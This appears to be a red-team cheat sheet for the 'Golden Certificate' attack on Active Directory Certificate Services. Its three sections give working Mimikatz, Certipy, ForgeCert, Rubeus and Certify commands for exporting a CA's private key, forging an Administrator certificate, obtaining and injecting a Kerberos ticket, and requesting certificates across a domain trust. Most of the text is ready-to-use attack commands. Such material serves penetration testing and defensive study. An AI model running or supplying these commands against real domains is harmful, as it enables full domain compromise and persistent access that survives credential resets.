# Golden Certificate & CA Key Theft

With local Administrator privileges on the Certificate Authority (CA) server, exporting the CA's private key allows offline signing of arbitrary certificates (valid until the CA cert expires or is revoked—surviving `krbtgt` resets).

---

## 1. Export the CA Private Key

{% tabs %}
{% tab title="Windows (Mimikatz)" %}
```text
privilege::debug
crypto::certificates /systemstore:local_machine /export
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
certipy ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -backup
```
{% endtab %}
{% endtabs %}

---

## 2. Forge a Certificate Offline

{% tabs %}
{% tab title="Windows (ForgeCert + Rubeus)" %}
```cmd
ForgeCert.exe --CaCertPath C:\AD\Tools\ca.pfx --CaCertPassword <CA_PASS> \
  --Subject "CN=Administrator" --SubjectAltName Administrator@<DOMAIN> \
  --NewCertPath C:\AD\Tools\loot\forged_admin.pfx --NewCertPassword P@ss123!

Rubeus.exe asktgt /user:Administrator /certificate:C:\AD\Tools\loot\forged_admin.pfx /password:P@ss123! /ptt
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
certipy forge -ca-pfx '<CA_NAME>.pfx' -upn 'Administrator@<DOMAIN>' -subject 'CN=Administrator,CN=Users,<BASE_DN>' -out forged_admin.pfx
certipy auth -pfx forged_admin.pfx -dc-ip <DC_IP>
```
{% endtab %}
{% endtabs %}

---

## 3. Cross-Trust AD CS Note

If a CA in a parent or trusted domain permits enrollment by principals from a child/trusted domain, specify the target domain's admin UPN (if vulnerable to ESC1/ESC6) to request a certificate across the trust boundary:

```cmd
Certify.exe request /ca:<PARENT_CA_FQDN>\<CA_NAME> /template:<TEMPLATE> /altname:Administrator@<PARENT_DOMAIN>
```

